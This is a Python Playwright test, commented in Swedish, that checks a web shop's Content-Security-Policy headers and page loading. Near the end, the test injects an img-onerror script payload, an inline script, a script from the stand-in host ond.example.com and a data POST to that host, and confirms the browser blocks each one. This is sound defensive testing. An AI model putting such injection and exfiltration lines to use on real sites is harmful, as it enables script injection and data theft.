"""Webbhotellets regler (docs/_headers och docs/.htaccess): varje sida och verktyg går igenom säkerhetsreglerna, och insmugglad kod stoppas.
Den lokala servern (scripts/server.py) skickar samma regler som webbhotellet, så alla andra tester kör också med dem."""
import atexit, base64, glob, hashlib, json, os, re, socket, subprocess, sys, time, urllib.request
from playwright.sync_api import sync_playwright

# En egen server med precis de regler som webbhotellet skickar
with socket.socket() as so: so.bind(("127.0.0.1", 0)); PORT = so.getsockname()[1]
srv = subprocess.Popen([sys.executable, "scripts/server.py", str(PORT), "docs", "--strikt"], stdout=subprocess.DEVNULL); atexit.register(srv.kill)
for _ in range(60):
    try: urllib.request.urlopen(f"http://127.0.0.1:{PORT}/"); break
    except OSError: time.sleep(.1)
B = f"http://localhost:{PORT}/"
fel = []
def ok(v, t):
    if not v: fel.append(t); print("FEL:", t)

# ---------- Filerna ----------
H = open("docs/_headers", encoding="utf8").read(); A = open("docs/.htaccess", encoding="utf8").read()
csp = re.search(r"Content-Security-Policy: (.*)", H)[1]; R = {x.split()[0]: x.split()[1:] for x in csp.split("; ")}
ok(csp in A, "samma säkerhetsregler i båda filerna"); ok(max(map(len, H.splitlines())) < 2000, "Cloudflare tar högst 2 000 tecken på en rad")
ok("'unsafe-inline'" not in R["script-src"] and "'unsafe-eval'" not in R["script-src"] and "*" not in " ".join(R["script-src"]).replace("https://*.firebasedatabase.app", ""), "skript ska bara få köra om vi har skrivit dem")
ok(all(k in H and k in A for k in ("X-Content-Type-Options", "Referrer-Policy", "Strict-Transport-Security", "Permissions-Policy")), "alla regler ska vara med")
ok(len(set(re.findall(r"^/\S+", H, re.M))) == len(re.findall(r"^/\S+", H, re.M)), "samma filtyp får inte ha två regler")
S = set()
for f in glob.glob("docs/**/*.html", recursive=True):
    for a, t in re.findall(r"<script([^>]*)>(.*?)</script>", open(f, encoding="utf8").read(), re.S):
        if t and "ld+json" not in a: S.add(t)
for t in S: ok(f"'sha256-{base64.b64encode(hashlib.sha256(t.encode()).digest()).decode()}'" in R["script-src"], "ett skript i sidorna saknas i reglerna: " + t[:60])
for f in ("site.js", "bord3d.js"): ok(not re.search(r"(?<![\w.$])eval\(|new Function\(", open("docs/assets/" + f, encoding="utf8").read()), f + " får inte använda eval")
typer = {os.path.splitext(f)[1][1:] for f in glob.glob("docs/assets/**/*.*", recursive=True) if os.path.isfile(f)}
ok(not [t for t in typer if f"/assets/*.{t}\n" not in H and t not in ("txt",)], f"filtyper utan regel för hur länge de sparas: {[t for t in typer if f'/assets/*.{t}' not in H]}")
bj = json.load(open("butik.json", encoding="utf8"))
if "github.io" in bj["adress"]: ok("RewriteEngine" not in A, "ingen omdirigering utan egen domän")
# En öppen butik behöver ett riktigt webbhotell
r = subprocess.run(["node", "-e", 'import("./scripts/butik.mjs").then(m=>console.log(m.hinder().map(x=>x.namn).join("|")))'], capture_output=True, text=True)
ok(("Sajten ligger på GitHub Pages" in r.stdout) == (not bj["webbhotell"]), "kontrollen ska stoppa en butik på GitHub Pages: " + r.stdout[-200:] + r.stderr[-200:])

# ---------- Sidorna ----------
SIDOR = ["", "handla/", "handla/vinglas/", "glas/bourgogne/", "hitta/", "glasguiden/", "present/", "upptack/", "dukning/?3d", "drinkar/", "drinkar/negroni/", "skal/", "set/", "brollop/", "glasskap/", "journal/", "om/", "villkor/", "varumarken/"]
LYSSNA = "window.__v=[];addEventListener('securitypolicyviolation',e=>__v.push(e.effectiveDirective+' '+(e.blockedURI||'')+' '+(e.sample||'')));localStorage.setItem('skal-consent','no')"
with sync_playwright() as p:
    b = p.chromium.launch(executable_path=os.environ.get("CHROME") or None, args=["--enable-unsafe-swiftshader"])
    c = b.new_context(viewport={"width": 1366, "height": 800}, service_workers="block", accept_downloads=True); c.add_init_script(LYSSNA)
    c.route("**/*.mp4*", lambda r: r.abort())
    pg = c.new_page(); errs = []; pg.on("pageerror", lambda e: errs.append(str(e))); pg.set_default_timeout(8000)
    for s in SIDOR:
        r = pg.goto(B + s); pg.wait_for_timeout(500 if "3d" not in s else 2500)
        ok(r.headers.get("content-security-policy") == csp, f"{s or 'start'}: servern skickar inte reglerna")
        ok(pg.evaluate("document.documentElement.classList.contains('lux')"), f"{s or 'start'}: skriptet körde inte"); v = pg.evaluate("__v"); ok(not v, f"{s or 'start'}: stoppat av reglerna: {v[:3]}")
        if "3d" in s:
            ok(pg.evaluate("!!document.querySelector('.t3d canvas,#table3d canvas,canvas')"), "3D-bordet ska gå att rita")
            with pg.expect_download() as d: pg.click("#tPhoto")
            ok(d.value.suggested_filename.endswith((".jpg", ".png")) and not pg.evaluate("__v"), f"bilden av bordet: {pg.evaluate('__v')}")
    # Produktens bild skrivs av ett litet skript i sidan, i rätt läge
    pg.goto(B + "glas/bourgogne/"); ok("p-bourgogne-1200" in pg.get_attribute("#mstage img", "src") and pg.get_attribute("#mstage img", "alt"), "produktbilden")
    html = open("docs/glas/bourgogne/index.html", encoding="utf8").read()
    c2 = b.new_context(service_workers="block"); c2.add_init_script(LYSSNA + ";localStorage.setItem('skal-skin','light')"); c2.route("**/assets/site.js*", lambda r: r.fulfill(status=200, content_type="text/javascript", body="document.documentElement.classList.add('lux')"))
    t = c2.new_page(); t.goto(B + "glas/bourgogne/"); ok("d-bourgogne-1200" in t.get_attribute("#mstage img", "src"), "ljust läge ska ha dagsljusbilden innan skriptet är hämtat")
    ok(t.evaluate("!!document.querySelector('link[rel=preload][href*=\"d-bourgogne-1200\"]')"), "bilden ska hämtas i förväg"); t.goto(B + "handla/"); ok(t.evaluate("document.querySelector('#products img[data-pimg]').getAttribute('src').startsWith('assets/d-')"), "Handla i ljust läge"); ok(not t.evaluate("__v"), "småskripten stoppades"); c2.close()
    # Sidan laddades inte klart: besked och en knapp som fungerar
    c3 = b.new_context(service_workers="block"); c3.add_init_script(LYSSNA); c3.route("**/assets/site.js*", lambda r: r.abort()); t = c3.new_page(); t.goto(B); t.wait_for_selector("#nojs:visible"); ok("laddades inte klart" in t.inner_text("#nojs"), "beskedet när skriptet saknas")
    t.evaluate("window.kvar=1"); t.click("#nojs button"); t.wait_for_load_state("load"); t.wait_for_timeout(300); ok(t.evaluate("!window.kvar"), "knappen Ladda om"); c3.close()
    # Insmugglad kod stoppas av webbläsaren
    pg.goto(B + "om/"); pg.evaluate("""()=>{const d=document.createElement('div');d.innerHTML='<img src=x onerror="window.ond=1">';document.body.append(d);const s=document.createElement('script');s.textContent='window.ond=2';document.body.append(s);const u=document.createElement('script');u.src='https://ond.example.com/x.js';document.body.append(u)}"""); pg.wait_for_timeout(600)
    ok(pg.evaluate("window.ond===undefined") and len(pg.evaluate("__v")) >= 3, f"insmugglad kod ska stoppas: {pg.evaluate('[window.ond,__v.length]')}")
    svar = pg.evaluate("fetch('https://ond.example.com/',{method:'POST',body:'x'}).then(()=>'gick',()=>'stopp')"); ok(svar == "stopp", "sajten ska inte kunna skicka data till en okänd server")
    # En adress som inte finns
    r = pg.goto(B + "finns/inte/alls/"); pg.wait_for_timeout(500); ok(r.status == 404 and pg.evaluate("document.documentElement.classList.contains('lux')") and "inte" in pg.inner_text(".toast"), "404-sidan ska fungera i en djup adress")
    ok(not errs, str(errs)); b.close()
print("vard ok" if not fel else f"{len(fel)} fel"); raise SystemExit(1 if fel else 0)
